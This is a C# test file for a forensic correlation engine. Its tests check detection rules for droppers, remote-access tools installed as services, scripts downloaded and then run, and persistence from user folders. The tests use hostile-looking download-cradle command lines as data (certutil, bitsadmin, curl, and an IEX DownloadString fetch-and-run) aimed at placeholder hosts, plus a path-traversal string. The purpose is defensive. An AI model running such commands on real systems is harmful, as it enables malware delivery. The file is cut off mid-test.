using System.Text.Json;
using ForenSight.Core;
using ForenSight.Modules.Analyzers;
using ForenSight.Modules.Common;
using Xunit;
using static ForenSight.Tests.Functional.CorrelationKit;

namespace ForenSight.Tests.Functional;

/// <summary>P2 batch 3: Dropper, Remote-control, Script download, Service from a user folder, Task program (positives, §6 negatives, guards, sidecar, normaliser, coverage, keep-cited, determinism).</summary>
public sealed class CorrelationP2B3Tests
{
    private const string Sid = Dom + "-1001";
    private static string T(int min) => new DateTime(2026, 10, 2, 9, 0, 0, DateTimeKind.Utc).AddMinutes(min).ToString("yyyy-MM-ddTHH:mm:ssZ");
    private static readonly string Sha = new('a', 40);

    private static Fact Dl(string path, int min) => Mod("crossplatform.browser", "Downloads", ("target_path", path), ("start_utc", T(min)), ("source_url", "https://example.test/f"));

    [Fact]
    public void Dropper_downloaded_ran_copied_itself_and_started_at_logon()
    {
        const string orig = @"C:\Users\raj\Downloads\setup.exe", copy = @"C:\Users\raj\AppData\Roaming\svc\updater.exe";
        var facts = new List<Fact>
        {
            Dl(orig, 0), Bam(Sid, T(5), orig),
            Art("Amcache", ("path", orig.ToLowerInvariant()), ("sha1", Sha), ("key_last_write_utc", T(6)), ("signature_status", "Unsigned")),
            Art("Amcache", ("path", copy.ToLowerInvariant()), ("sha1", Sha), ("key_last_write_utc", T(7)), ("signature_status", "Unsigned")),
            Art("Run Keys", ("name", "Updater"), ("hive", "HKCU"), ("executable", copy), ("command", copy)),
        };
        var f = Assert.Single(Findings(Run(facts), "COR-DROPPER-01"));
        Assert.Equal(Severity.Medium, f.Severity);
        Assert.Equal(new[] { "record", "record", "identity", "record" }, Steps(f).Skip(1).Select(s => s.GetProperty("link_type").GetString()));
        // a different SHA-1 on the copy is a different binary: no finding
        facts[3] = Art("Amcache", ("path", copy.ToLowerInvariant()), ("sha1", new string('b', 40)), ("key_last_write_utc", T(7)), ("signature_status", "Unsigned"));
        Assert.Empty(Findings(Run(facts), "COR-DROPPER-01"));
        // the same path is not a copy
        facts[3] = Art("Amcache", ("path", orig.ToLowerInvariant()), ("sha1", Sha), ("key_last_write_utc", T(7)), ("signature_status", "Unsigned"));
        Assert.Empty(Findings(Run(facts), "COR-DROPPER-01"));
    }

    [Fact]
    public void Remote_control_tool_present_ran_and_registered_as_a_service()
    {
        const string exe = @"C:\Users\raj\Downloads\AnyDesk.exe";
        var facts = new List<Fact>
        {
            Bam(Sid, T(0), exe),
            Art("UserAssist", ("user", "raj"), ("last_executed_utc", T(1)), ("name_rot13_decoded", exe)),
            Evt("Service Installs", "7045", T(2), ("data_ImagePath", exe), ("data_ServiceName", "AnyDesk")),
        };
        var f = Assert.Single(Findings(Run(facts), "COR-RAT-01"));
        Assert.Equal(Severity.Medium, f.Severity);
        Assert.Empty(Findings(Run(new[] { Bam(Sid, T(0), @"C:\Users\raj\Downloads\notepadx.exe") }), "COR-RAT-01"));
    }

    [Fact]
    public void Script_download_with_a_literal_destination_links_to_the_run()
    {
        const string dest = @"C:\Users\raj\AppData\Local\Temp\a.ps1";
        var facts = new List<Fact>
        {
            Evt("Process Execution", "4104", T(0), ("script_text", $"Invoke-WebRequest http://example.test/a.ps1 -OutFile {dest}")),
            Bam(Sid, T(3), dest),
        };
        var f = Assert.Single(Findings(Run(facts), "COR-DLRUN-01"));
        Assert.Equal(Severity.Medium, f.Severity);
        Assert.Contains("a.ps1", f.Fields["title"]);
        // a variable-built destination yields no key
        facts[0] = Evt("Process Execution", "4104", T(0), ("script_text", "Invoke-WebRequest http://example.test/a.ps1 -OutFile $dest"));
        Assert.Empty(Findings(Run(facts), "COR-DLRUN-01"));
    }

    [Theory]
    [InlineData("iwr http://u/x -OutFile C:\\t\\a.exe", "/t/a.exe")]
    [InlineData("(New-Object Net.WebClient).DownloadFile('http://u/x','C:\\t\\b.exe')", "/t/b.exe")]
    [InlineData("certutil.exe -urlcache -split -f http://u/x C:\\t\\c.exe", "/t/c.exe")]
    [InlineData("bitsadmin /transfer j /download /priority high http://u/x C:\\t\\d.exe", "/t/d.exe")]
    [InlineData("curl.exe -s -o \"C:\\t dir\\e.exe\" http://u/x", "/t dir/e.exe")]
    [InlineData("curl --output C:\\t\\f.exe http://u/x", "/t/f.exe")]
    [InlineData("iwr http://u/x -OutFile $env:TEMP\\a.exe", null)]
    [InlineData("iwr http://u/x -OutFile a.exe", null)]
    [InlineData("-o C:\\t\\g.exe", null)]
    [InlineData("IEX (New-Object Net.WebClient).DownloadString('http://u/x')", null)]
    public void Command_target_reads_only_the_literal_destination_of_recognised_forms(string cmd, string? want) =>
        Assert.Equal(want, JoinKeys.CommandTarget(cmd));

    [Fact]
    public void Command_target_bounds_hostile_input()
    {
        var huge = new string('"', 200_000) + " -OutFile " + new string('x', 200_000);
        Assert.Null(JoinKeys.CommandTarget(huge));
        Assert.Null(JoinKeys.CommandTarget(string.Concat(Enumerable.Repeat("curl -o ", 50_000))));
        Assert.Null(JoinKeys.CommandTarget(null));
    }

    [Fact]
    public void Service_from_a_user_folder_ran()
    {
        const string exe = @"C:\Users\Public\svc.exe";
        var facts = new List<Fact> { Evt("Service Installs", "7045", T(0), ("data_ImagePath", exe), ("data_ServiceName", "Helper")), Bam(Sid, T(2), exe) };
        Assert.Single(Findings(Run(facts), "COR-SVCUSER-01"));
        facts[0] = Evt("Service Installs", "7045", T(0), ("data_ImagePath", @"C:\Program Files\Neutral\svc.exe"), ("data_ServiceName", "Helper"));
        facts[1] = Bam(Sid, T(2), @"C:\Program Files\Neutral\svc.exe");
        Assert.Empty(Findings(Run(facts), "COR-SVCUSER-01"));
    }

    [Fact]
    public void Task_program_in_a_user_folder_fires_only_when_not_trusted()
    {
        const string exe = @"C:\Users\raj\AppData\Roaming\x\upd.exe";
        Fact Task(string sig) => Art("Scheduled Tasks", ("task_name", "Upd"), ("executable", exe), ("exec_command", exe), ("signature_status", sig), ("registration_date", T(0)));
        Assert.Single(Findings(Run(new[] { Task("Unsigned"), Bam(Sid, T(4), exe) }), "COR-TASKUSER-01"));
        Assert.Empty(Findings(Run(new[] { Task("Trusted"), Bam(Sid, T(4), exe) }), "COR-TASKUSER-01"));
    }

    [Fact]
    public void Coverage_lists_every_new_rule()
    {
        var cov = Coverage(Run(new[] { Bam(Sid, T(0), @"C:\x\a.exe") })).Fields["rules"]!;
        foreach (var id in new[] { "COR-DROPPER-01", "COR-RAT-01", "COR-DLRUN-01", "COR-SVCUSER-01", "COR-TASKUSER-01" }) Assert.Contains(id, cov);
    }

    // ---- shared builders ----------------------------------------------------------------------------

    private const string Orig = @"C:\Users\raj\Downloads\setup.exe", Copy = @"C:\Users\raj\AppData\Roaming\svc\updater.exe";
    private const string Dest = @"C:\Users\raj\AppData\Local\Temp\a.ps1";
    private const string Iwr = "Invoke-WebRequest http://example.test/a.ps1 -OutFile " + Dest;
    private const string SvcExe = @"C:\Users\Public\svc.exe";
    private const string TaskExe = @"C:\Users\raj\AppData\Roaming\x\upd.exe";
    private const string RatExe = @"C:\Users\raj\Downloads\AnyDesk.exe";

    private static Fact Amc(string path, string sha, int min, string sig = "Unsigned", string? risk = null)
    {
        var f = new List<(string, string)> { ("path", path.ToLowerInvariant()), ("sha1", sha), ("key_last_write_utc", T(min)), ("signature_status", sig) };
        if (risk is not null) f.Add(("risk_indicator", risk));
        return Art("Amcache", f.ToArray());
    }

    private static Fact RunKey(string exe, string? command = null) => Art("Run Keys", ("name", "Updater"), ("hive", "HKCU"), ("executable", exe), ("command", command ?? exe));
    private static Fact Proc(string pid, string image, string cmd = "") => Mod("crossplatform.liveioc", "Process Snapshot", ("pid", pid), ("image", image), ("cmdline", cmd));
    private static Fact Net(string pid) => Mod("crossplatform.liveioc", "Network Connections", ("pid", pid), ("remote_address", "203.0.113.7:443"), ("state", "ESTABLISHED"));
    private static Fact Svc(string exe, int min, string id = "7045") => Evt("Service Installs", id, T(min), (id == "7045" ? "data_ImagePath" : "data_ServiceFileName", exe), ("data_ServiceName", "Helper"));
    private static Fact Cmd4104(string text, int min = 0) => Evt("Process Execution", "4104", T(min), ("script_text", text));
    private static Fact Flag(string subject, Severity sev) =>   // mirrors the analyzer: download_target is parsed from the whole command
        Finding("analyzers.liveioc", "Suspicious Command Behaviour", sev, ("subject", subject), ("download_target", JoinKeys.CommandTarget(subject) ?? ""));
    private static Fact TaskRow(string sig, string exe = TaskExe, string? cmd = null) =>
        Art("Scheduled Tasks", ("task_name", "Upd"), ("executable", exe), ("exec_command", cmd ?? exe), ("signature_status", sig), ("registration_date", T(0)));

    private static List<Fact> DropperChain(string origSig = "Unsigned", string copySig = "Unsigned", string? copyRisk = null, string copy = Copy) => new()
    {
        Dl(Orig, 0), Bam(Sid, T(5), Orig), Amc(Orig, Sha, 6, origSig), Amc(copy, Sha, 7, copySig, copyRisk), RunKey(copy),
    };

    private static string[] Links(Fact f) => Steps(f).Skip(1).Select(s => s.GetProperty("link_type").GetString()!).ToArray();
    private static string[] StepNames(Fact f) => Steps(f).Select(s => s.GetProperty("step").GetString()!).ToArray();
    private static Fact One(IEnumerable<Fact> facts, string rule) => Assert.Single(Findings(Run(facts), rule));
    private static void None(IEnumerable<Fact> facts, string rule) => Assert.Empty(Findings(Run(facts), rule));

    private static JsonElement Rule(IEnumerable<Fact> output, string id) =>
        JsonDocument.Parse(Coverage(output).Fields["rules"]).RootElement.EnumerateArray().Single(r => r.GetProperty("rule_id").GetString() == id);

    private static readonly string[] B3Rules = { "COR-DROPPER-01", "COR-RAT-01", "COR-DLRUN-01", "COR-SVCUSER-01", "COR-TASKUSER-01" };

    // ---- COR-DROPPER-01 -----------------------------------------------------------------------------

    [Fact]
    public void Dropper_full_chain_with_both_optional_steps_lists_seven_steps_and_the_right_links()
    {
        var facts = DropperChain(); facts.Add(Proc("4242", Copy)); facts.Add(Net("4242"));
        var f = One(facts, "COR-DROPPER-01");
        Assert.Equal(Severity.Medium, f.Severity);
        Assert.Equal("7 of 7 steps (2 optional)", f.Fields["completeness"]);
        Assert.Equal(new[] { "Downloaded", "Program ran", "File hash recorded", "Copy of file found", "Set to start automatically", "Running now", "Connected" }, StepNames(f));
        Assert.Equal(new[] { "record", "record", "identity", "record", "record", "record" }, Links(f));
        Assert.Equal("Sha1", Steps(f)[3].GetProperty("join_key").GetString());
    }

    [Fact]
    public void Dropper_without_the_optional_steps_still_fires_and_says_so()
    {
        var f = One(DropperChain(), "COR-DROPPER-01");
        Assert.Equal("5 of 7 steps (2 optional)", f.Fields["completeness"]);
        Assert.Equal(Severity.Medium, f.Severity);
    }

    [Fact]
    public void Dropper_never_reaches_critical_and_the_mixed_links_keep_it_at_medium()
    {
        var f = One(DropperChain(), "COR-DROPPER-01");
        Assert.True(f.Severity <= Severity.High);
        Assert.Contains(Links(f), l => l != "identity");
    }

    [Fact]
    public void Dropper_ran_before_it_was_downloaded_is_no_finding()
    {
        var facts = DropperChain(); facts[1] = Bam(Sid, T(-5), Orig);
        None(facts, "COR-DROPPER-01");
    }

    [Fact]
    public void Dropper_a_run_of_a_different_file_is_no_finding()
    {
        var facts = DropperChain(); facts[1] = Bam(Sid, T(5), @"C:\Users\raj\Downloads\other.exe");
        None(facts, "COR-DROPPER-01");
    }

    [Fact]
    public void Dropper_same_file_name_in_another_folder_is_no_finding()
    {
        var facts = DropperChain(); facts[1] = Bam(Sid, T(5), @"C:\Users\raj\Documents\setup.exe");
        None(facts, "COR-DROPPER-01");
    }

    [Fact]
    public void Dropper_start_at_logon_naming_another_file_is_no_finding()
    {
        var facts = DropperChain(); facts[4] = RunKey(@"C:\Users\raj\AppData\Roaming\svc\different.exe");
        None(facts, "COR-DROPPER-01");
    }

    [Fact]
    public void Dropper_noise_marked_download_is_no_anchor()
    {
        var facts = DropperChain(); facts[0] = Stamp(facts[0]);
        None(facts, "COR-DROPPER-01");
    }

    [Fact]
    public void Dropper_undated_process_snapshot_cannot_stand_in_for_the_run()
    {
        var facts = DropperChain(); facts[1] = Proc("77", Orig);
        None(facts, "COR-DROPPER-01");
    }

    [Fact]
    public void Dropper_hash_step_needs_a_sha1()
    {
        var facts = DropperChain(); facts[2] = Art("Amcache", ("path", Orig.ToLowerInvariant()), ("key_last_write_utc", T(6)), ("signature_status", "Unsigned"));
        None(facts, "COR-DROPPER-01");
    }

    [Theory]
    [InlineData("Unsigned", null, true)]
    [InlineData("Untrusted", null, true)]
    [InlineData("Trusted", null, false)]
    [InlineData("NotApplicable", null, false)]
    [InlineData("Unreadable", null, false)]
    [InlineData("Trusted", "Executed from Temp", true)]
    [InlineData("Trusted", "   ", false)]
    public void Dropper_guard_on_the_copy_is_not_trusted_or_a_risk_indicator(string sig, string? risk, bool fires) =>
        Assert.Equal(fires ? 1 : 0, Findings(Run(DropperChain(copySig: sig, copyRisk: risk)), "COR-DROPPER-01").Count);

    [Fact]
    public void Dropper_guard_looks_at_the_copy_row_only()
    {
        One(DropperChain(origSig: "Trusted", copySig: "Unsigned"), "COR-DROPPER-01");
        None(DropperChain(origSig: "Unsigned", copySig: "Trusted"), "COR-DROPPER-01");
    }

    [Fact]
    public void Dropper_copy_outside_a_staging_folder_is_no_finding()
    {
        None(DropperChain(copy: @"C:\Program Files\Neutral\updater.exe"), "COR-DROPPER-01");
        None(DropperChain(copy: @"C:\ProgramData\Microsoft\Neutral\updater.exe"), "COR-DROPPER-01");
    }

    [Fact]
    public void Dropper_copy_with_the_same_path_but_other_letter_case_is_not_a_copy()
    {
        var facts = DropperChain(); facts[3] = Amc(Orig.ToUpperInvariant(), Sha, 7);
        None(facts, "COR-DROPPER-01");
    }

    [Fact]
    public void Dropper_distinct_step_rejects_the_same_path_and_accepts_another()
    {
        Playbook Pb() => new("TEST-01", "Test", Triage.Execution, new[]
        {
            new Step("Downloaded", new[] { ActKind.Downloaded }),
            new Step("Seen", new[] { ActKind.FileSeen }, null, JoinKind.Path, AllowUndated: true),
            new Step("Copy", new[] { ActKind.FileSeen }, null, JoinKind.Sha1, AllowUndated: true, Distinct: true),
        }, new[] { "x" });
        int Count(Fact copy)
        {
            var list = new List<Fact> { Dl(Orig, 0), Amc(Orig, Sha, 6), copy };
            var e = new CorrelationEngine(null, new[] { Pb() });
            for (var i = 0; i < list.Count; i++) e.Observe(list[i], i);
            return e.Finish(list).Findings.Count(x => x.Fields.GetValueOrDefault("rule_id") == "TEST-01");
        }
        Assert.Equal(0, Count(Amc(Orig, Sha, 7)));
        Assert.Equal(1, Count(Amc(Copy, Sha, 7)));
    }

    [Fact]
    public void Dropper_connected_step_joins_on_the_pid_of_the_running_copy_only()
    {
        var facts = DropperChain(); facts.Add(Proc("4242", Copy)); facts.Add(Net("9999"));
        Assert.Equal("6 of 7 steps (2 optional)", One(facts, "COR-DROPPER-01").Fields["completeness"]);
    }

    [Fact]
    public void Dropper_running_now_must_be_the_copy_not_the_original()
    {
        var facts = DropperChain(); facts.Add(Proc("4242", Orig));
        Assert.DoesNotContain("Running now", StepNames(One(facts, "COR-DROPPER-01")));
    }

    // ---- COR-RAT-01 ---------------------------------------------------------------------------------

    private static List<Fact> RatChain() => new()
    {
        Bam(Sid, T(0), RatExe), Art("UserAssist", ("user", "raj"), ("last_executed_utc", T(1)), ("name_rot13_decoded", RatExe)),
        Evt("Service Installs", "7045", T(2), ("data_ImagePath", RatExe), ("data_ServiceName", "AnyDesk")),
    };

    [Fact]
    public void Rat_positive_lists_links_steps_and_completeness()
    {
        var f = One(RatChain(), "COR-RAT-01");
        Assert.Equal(Severity.Medium, f.Severity);
        Assert.Equal("3 of 5 steps (2 optional)", f.Fields["completeness"]);
        Assert.Equal(new[] { "record", "record" }, Links(f));
        Assert.Equal(new[] { "Remote-control program found", "Program ran", "Set to start automatically" }, StepNames(f));
    }

    [Fact]
    public void Rat_with_running_now_and_connected_lists_all_five()
    {
        var facts = RatChain(); facts.Add(Proc("500", RatExe)); facts.Add(Net("500"));
        var f = Assert.Single(Findings(Run(facts), "COR-RAT-01"), x => x.Fields["completeness"]!.StartsWith("5 of 5"));
        Assert.Equal("5 of 5 steps (2 optional)", f.Fields["completeness"]);
        Assert.Equal(new[] { "record", "record", "record", "record" }, Links(f));
    }

    [Fact]
    public void Rat_one_program_seen_by_three_execution_sources_is_one_finding()
    {
        var facts = new List<Fact>
        {
            Bam(Sid, T(0), RatExe), Art("UserAssist", ("user", "raj"), ("last_executed_utc", T(1)), ("name_rot13_decoded", RatExe)),
            Art("Prefetch", ("executable", "ANYDESK.EXE"), ("executable_path", RatExe), ("last_run_times_utc", T(2))),
            Evt("Service Installs", "7045", T(3), ("data_ImagePath", RatExe), ("data_ServiceName", "AnyDesk")),
        };
        Assert.Single(Findings(Run(facts), "COR-RAT-01"));
    }

    [Fact]
    public void Rat_anchored_on_a_download_and_set_to_start_by_a_run_key()
    {
        Assert.Single(Findings(Run(new List<Fact> { Dl(RatExe, 0), Bam(Sid, T(2), RatExe), RunKey(RatExe) }), "COR-RAT-01"));
    }

    [Theory]
    [InlineData(@"C:\Users\raj\Downloads\notepadx.exe")]
    [InlineData(@"C:\Users\raj\Downloads\anydeskish_notes.exe")]
    [InlineData(@"C:\Users\raj\Downloads\teamviewerless.exe")]
    public void Rat_non_remote_access_names_are_no_finding(string exe)
    {
        var facts = new List<Fact> { Bam(Sid, T(0), exe), Evt("Service Installs", "7045", T(2), ("data_ImagePath", exe), ("data_ServiceName", "X")) };
        None(facts, "COR-RAT-01");
    }

    [Fact]
    public void Rat_service_before_the_run_is_out_of_order()
    {
        var facts = RatChain(); facts[0] = Bam(Sid, T(10), RatExe); facts[1] = Art("UserAssist", ("user", "raj"), ("last_executed_utc", T(11)), ("name_rot13_decoded", RatExe));
        None(facts, "COR-RAT-01");
    }

    [Fact]
    public void Rat_service_for_a_different_program_is_no_finding()
    {
        var facts = RatChain(); facts[2] = Evt("Service Installs", "7045", T(2), ("data_ImagePath", @"C:\Users\raj\Downloads\Other.exe"), ("data_ServiceName", "X"));
        None(facts, "COR-RAT-01");
    }

    [Fact]
    public void Rat_same_leaf_in_another_folder_is_no_finding()
    {
        var facts = RatChain(); facts[2] = Evt("Service Installs", "7045", T(2), ("data_ImagePath", @"C:\Users\raj\Documents\AnyDesk.exe"), ("data_ServiceName", "X"));
        None(facts, "COR-RAT-01");
    }

    [Fact]
    public void Rat_noise_marked_rows_are_no_anchor()
    {
        None(RatChain().Select(f => Stamp(f)).ToList(), "COR-RAT-01");
    }

    [Fact]
    public void Rat_installed_applications_row_is_never_the_anchor()
    {
        var facts = new List<Fact>
        {
            Art("Installed Applications", ("name", "AnyDesk"), ("install_location", RatExe), ("key_last_write_utc", T(0))),
            Evt("Service Installs", "7045", T(2), ("data_ImagePath", RatExe), ("data_ServiceName", "AnyDesk")),
        };
        None(facts, "COR-RAT-01");
    }

    [Fact]
    public void Rat_family_is_anchor_only_and_never_a_lone_signal()
    {
        var lone = new List<Fact> { Bam(Sid, T(0), RatExe), Dl(RatExe, 1), Evt("Service Installs", "7045", T(2), ("data_ImagePath", @"C:\Windows\Neutral\anydesk.exe"), ("data_ServiceName", "X")) };
        var all = Run(lone);
        Assert.Empty(Findings(all, "COR-RAT-01"));
        foreach (var u in Findings(all, "COR-UNLINKED-01")) Assert.DoesNotContain("anydesk", u.Fields["steps"], StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public void Rat_run_without_a_date_is_allowed_when_it_is_a_live_process()
    {
        Assert.Single(Findings(Run(new List<Fact> { Dl(RatExe, 0), Proc("12", RatExe), RunKey(RatExe) }), "COR-RAT-01"));
    }

    [Fact]
    public void Rat_builtin_names_cover_the_whole_plan_list_and_sidecar_never_overrides_a_family()
    {
        var names = CorrelationTable.CatalogueFamilies(null);
        foreach (var n in new[] { "anydesk", "teamviewer", "screenconnect", "connectwisecontrol", "rustdesk", "ngrok", "splashtop", "atera", "meshagent", "tacticalrmm", "simplehelp", "remotepc", "supremo", "ultraviewer" })
            Assert.Equal(Family.RemoteAccess, names[n]);
        Assert.Equal(Family.Anonymity, names["tor"]);
        var merged = CorrelationTable.CatalogueFamilies(null, new[] { "bleachbit", "zzzdesk" });
        Assert.Equal(Family.AntiForensic, merged["bleachbit"]);
        Assert.Equal(Family.RemoteAccess, merged["zzzdesk"]);
    }

    private static string Sidecar(TempDirectory d, string content)
    {
        Directory.CreateDirectory(Path.Combine(d.Path, "encryption"));
        File.WriteAllText(Path.Combine(d.Path, "encryption", "remote-access-programs.txt"), content);
        return d.Path;
    }

    private static List<Fact> ZzzFacts() => new()
    {
        Bam(Sid, T(0), @"C:\Users\raj\Downloads\zzzdesk.exe"), Art("UserAssist", ("user", "raj"), ("last_executed_utc", T(1)), ("name_rot13_decoded", @"C:\Users\raj\Downloads\zzzdesk.exe")),
        Evt("Service Installs", "7045", T(2), ("data_ImagePath", @"C:\Users\raj\Downloads\zzzdesk.exe"), ("data_ServiceName", "Z")),
    };

    [Fact]
    public void Rat_sidecar_names_extend_the_list_skip_comments_and_blanks_and_are_disclosed()
    {
        using var d = new TempDirectory();
        var fp = new FootprintLog();
        var all = Run(ZzzFacts(), fp, Sidecar(d, "# remote tools\n\n  ZzzDesk.EXE \r\nother\n"));
        Assert.Single(Findings(all, "COR-RAT-01"));
        Assert.Contains(fp.Snapshot(), e => e.ModuleId == Corr && e.Detail.Contains("remote-access-programs.txt") && e.Detail.Contains("sha256="));
        Assert.DoesNotContain(fp.Snapshot(), e => e.ModuleId == Corr && e.Detail.Contains("no remote-access program dictionary"));
    }

    [Fact]
    public void Rat_without_a_sidecar_file_says_built_in_names_only()
    {
        var fp = new FootprintLog();
        var all = Run(ZzzFacts(), fp);
        Assert.Empty(Findings(all, "COR-RAT-01"));
        Assert.Contains(fp.Snapshot(), e => e.ModuleId == Corr && e.Detail.Contains("no remote-access program dictionary was supplied; built-in names only."));
    }

    [Fact]
    public void Rat_sidecar_over_one_megabyte_is_not_loaded_and_the_cap_is_disclosed()
    {
        using var d = new TempDirectory();
        var fp = new FootprintLog();
        var all = Run(ZzzFacts(), fp, Sidecar(d, "zzzdesk\n" + new string('x', 1024 * 1024 + 10)));
        Assert.Empty(Findings(all, "COR-RAT-01"));
        Assert.Contains(fp.Snapshot(), e => e.ModuleId == Corr && e.Detail.Contains("remote-access program dictionary") && e.Detail.Contains("exceeded the 1 MB"));
    }

    [Fact]
    public void Rat_sidecar_hostile_lines_do_not_throw_or_widen_the_match()
    {
        using var d = new TempDirectory();
        var hostile = string.Join("\n", "\0\0\0", "../../etc/passwd", new string('a', 200_000), "C:\\x\\y.exe", "*", ".*", "\u202Eevil", "zzzdesk");
        var all = Run(ZzzFacts().Append(Bam(Sid, T(0), @"C:\Users\raj\Downloads\notepadx.exe")), new FootprintLog(), Sidecar(d, hostile));
        Assert.Single(Findings(all, "COR-RAT-01"));
    }

    [Fact]
    public void Rat_empty_sidecar_file_loads_nothing_and_changes_nothing()
    {
        using var d = new TempDirectory();
        Assert.Single(Findings(Run(RatChain(), new FootprintLog(), Sidecar(d, "")), "COR-RAT-01"));
    }

    // ---- COR-DLRUN-01 -------------------------------------------------------------------------------

    [Fact]
    public void Dlrun_medium_links_by_target_to_the_run_and_reports_two_of_four()
    {
        var f = One(new[] { Cmd4104(Iwr), Bam(Sid, T(3), Dest) }, "COR-DLRUN-01");
        Assert.Equal(Severity.Medium, f.Severity);
        Assert.Equal("2 of 4 steps (2 optional)", f.Fields["completeness"]);
        Assert.Equal(new[] { "record" }, Links(f));
        Assert.Equal(new[] { "Download command ran", "Downloaded file ran" }, StepNames(f));
    }

    [Fact]
    public void Dlrun_set_to_start_step_is_optional_and_adds_a_record_link()
    {
        var f = One(new[] { Cmd4104(Iwr), Bam(Sid, T(3), Dest), RunKey(Dest) }, "COR-DLRUN-01");
        Assert.Equal("3 of 4 steps (2 optional)", f.Fields["completeness"]);
        Assert.Equal(new[] { "record", "record" }, Links(f));
    }

    [Fact]
    public void Dlrun_flagged_medium_command_adds_the_step_and_stays_medium()
    {
        var f = One(new[] { Cmd4104(Iwr), Flag(Iwr, Severity.Medium), Bam(Sid, T(3), Dest) }, "COR-DLRUN-01");
        Assert.Equal(Severity.Medium, f.Severity);
        Assert.Equal("3 of 4 steps (2 optional)", f.Fields["completeness"]);
        Assert.Contains("Command matched an indicator", StepNames(f));
    }

    [Fact]
    public void Dlrun_is_high_only_when_the_suspicious_command_finding_is_high()
    {
        var f = One(new[] { Cmd4104(Iwr), Flag(Iwr, Severity.High), Bam(Sid, T(3), Dest), RunKey(Dest) }, "COR-DLRUN-01");
        Assert.Equal(Severity.High, f.Severity);
        Assert.Equal("4 of 4 steps (2 optional)", f.Fields["completeness"]);
        Assert.Equal(new[] { "Download command ran", "Command matched an indicator", "Downloaded file ran", "Set to start automatically" }, StepNames(f));
    }

    [Fact]
    public void Dlrun_a_high_finding_on_a_different_command_does_not_raise_it()
    {
        var other = "Invoke-WebRequest http://example.test/b -OutFile C:\\Users\\raj\\AppData\\Local\\Temp\\b.ps1";
        var f = One(new[] { Cmd4104(Iwr), Flag(other, Severity.High), Bam(Sid, T(3), Dest) }, "COR-DLRUN-01");
        Assert.Equal(Severity.Medium, f.Severity);
        Assert.DoesNotContain("Command matched an indicator", StepNames(f));
    }

    [Fact]
    public void Dlrun_high_survives_a_long_command_whose_destination_sits_past_the_analyzer_excerpt()
    {
        var longCmd = "Invoke-WebRequest http://example.test/" + new string('q', 300) + " -OutFile " + Dest;
        var f = One(new[] { Cmd4104(longCmd), Flag(longCmd[..256] + "…", Severity.High) with { Fields = new Dictionary<string, string?>(Flag("x", Severity.High).Fields) { ["subject"] = longCmd[..256] + "…", ["download_target"] = JoinKeys.CommandTarget(longCmd) } }, Bam(Sid, T(3), Dest) }, "COR-DLRUN-01");
        Assert.Equal(Severity.High, f.Severity);
    }

    [Theory]
    [InlineData("4688")]
    [InlineData("run")]
    [InlineData("task")]
    [InlineData("snapshot")]
    [InlineData("persist")]
    public void Dlrun_anchors_on_every_command_carrying_source(string kind)
    {
        var cmd = $"curl.exe -s -o \"{Dest}\" http://example.test/a";
        Fact anchor = kind switch
        {
            "4688" => Evt("Process Execution", "4688", T(0), ("data_NewProcessName", @"C:\Windows\System32\curl.exe"), ("data_CommandLine", cmd), ("data_SubjectUserSid", Sid)),
            "run" => RunKey(@"C:\Windows\System32\curl.exe", cmd),
            "task" => Art("Scheduled Tasks", ("task_name", "T"), ("executable", @"C:\Windows\System32\curl.exe"), ("exec_command", @"C:\Windows\System32\powershell.exe"), ("exec_arguments", $"-Command Invoke-WebRequest http://example.test/a -OutFile {Dest}"), ("registration_date", T(0))),
            "snapshot" => Proc("31", @"C:\Windows\System32\curl.exe", cmd),
            _ => Mod("crossplatform.liveioc", "Persistence (Live Snapshot)", ("type", "run"), ("name", "n"), ("target", cmd)),
        };
        Assert.Single(Findings(Run(new[] { anchor, Bam(Sid, T(3), Dest) }), "COR-DLRUN-01"));
    }

    [Fact]
    public void Dlrun_scheduled_task_with_the_tool_in_the_command_and_the_flags_in_the_arguments_yields_a_target()
    {
        var task = Art("Scheduled Tasks", ("task_name", "T"), ("executable", @"C:\Windows\System32\curl.exe"), ("exec_command", @"C:\Windows\System32\curl.exe"), ("exec_arguments", $"-s -o \"{Dest}\" http://example.test/a"), ("registration_date", T(0)));
        Assert.Single(Findings(Run(new[] { task, Bam(Sid, T(3), Dest) }), "COR-DLRUN-01"));
    }

    [Fact]
    public void Dlrun_run_before_the_download_command_is_out_of_order()
    {
        None(new[] { Cmd4104(Iwr, 5), Bam(Sid, T(0), Dest) }, "COR-DLRUN-01");
    }

    [Fact]
    public void Dlrun_a_run_of_another_file_or_another_folder_is_no_finding()
    {
        None(new[] { Cmd4104(Iwr), Bam(Sid, T(3), @"C:\Users\raj\AppData\Local\Temp\b.ps1") }, "COR-DLRUN-01");
        None(new[] { Cmd4104(Iwr), Bam(Sid, T(3), @"C:\Users\raj\Downloads\a.ps1") }, "COR-DLRUN-01");
    }

    [Fact]
    public void Dlrun_noise_marked_command_is_no_anchor()
    {
        None(new[] { Stamp(Cmd4104(Iwr)), Bam(Sid, T(3), Dest) }, "COR-DLRUN-01");
    }

    [Fact]
    public void Dlrun_run_needs_a_dated_row()
    {
        None(new[] { Cmd4104(Iwr), Proc("8", Dest) }, "COR-DLRUN-01");
    }

    [Theory]
    [InlineData("-OutFile $dest")]
    [InlineData("-OutFile $env:TEMP\\a.ps1")]
    [InlineData("-OutFile %TEMP%\\a.ps1")]
    [InlineData("-OutFile .\\a.ps1")]
    [InlineData("-OutFile a.ps1")]
    [InlineData("-OutFile (Join-Path $env:TEMP a.ps1)")]
    [InlineData("-OutFile C:\\Users\\raj\\*.ps1")]
    public void Dlrun_variable_built_or_relative_destinations_never_link(string tail)
    {
        None(new[] { Cmd4104("Invoke-WebRequest http://example.test/a " + tail), Bam(Sid, T(3), Dest), Bam(Sid, T(3), "a.ps1") }, "COR-DLRUN-01");
    }

    [Fact]
    public void Dlrun_bare_download_string_is_no_finding()
    {
        None(new[] { Cmd4104("IEX (New-Object Net.WebClient).DownloadString('http://example.test/x')"), Bam(Sid, T(3), Dest) }, "COR-DLRUN-01");
    }

    [Fact]
    public void Dlrun_title_names_the_file_not_the_whole_command()
    {
        var f = One(new[] { Cmd4104(Iwr), Bam(Sid, T(3), Dest) }, "COR-DLRUN-01");
        Assert.StartsWith("Download Command Then Program Ran \u2014 a.ps1", f.Fields["title"]);
        Assert.DoesNotContain("Invoke-WebRequest", f.Fields["title"]);
    }

    [Fact]
    public void Dlrun_one_download_command_does_not_leak_to_a_run_of_a_second_file()
    {
        var f = One(new[] { Cmd4104(Iwr), Bam(Sid, T(3), Dest), Bam(Sid, T(4), @"C:\Users\raj\AppData\Local\Temp\c.ps1") }, "COR-DLRUN-01");
        Assert.Contains("a.ps1", f.Fields["evidence"]);
